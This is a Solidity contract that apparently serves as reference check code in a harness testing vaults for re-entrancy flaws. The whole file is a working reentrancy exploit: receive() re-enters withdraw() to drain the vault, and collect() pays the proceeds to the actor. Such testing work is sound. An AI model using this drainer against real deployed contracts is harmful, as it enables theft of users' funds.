// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

/// @title ReentrancyAttacker (hand-authored reference CHECK code)
/// @notice Untrusted-side check code for the re-entrancy reference sequence.
///         It is deployed and driven by the actor account only. Its own state
///         and events are never read by the oracle.
/// @dev receive() re-enters withdraw() with a low-level call and ignores the
///      result, so against a patched vault the outer withdraw still succeeds
///      (the sequence runs to completion and is simply not profitable).
interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    IVault public immutable vault;
    address public immutable actor;
    uint256 public stake;

    constructor(address vault_) {
        vault = IVault(vault_);
        actor = msg.sender;
    }

    function attack() external payable {
        require(msg.sender == actor, "actor only");
        require(msg.value > 0, "stake required");
        stake = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (msg.sender == address(vault) && address(vault).balance >= stake) {
            (bool ignored, ) = address(vault).call(abi.encodeWithSignature("withdraw()"));
            ignored;
        }
    }

    function collect() external {
        require(msg.sender == actor, "actor only");
        (bool ok, ) = actor.call{value: address(this).balance}("");
        require(ok, "collect failed");
    }
}
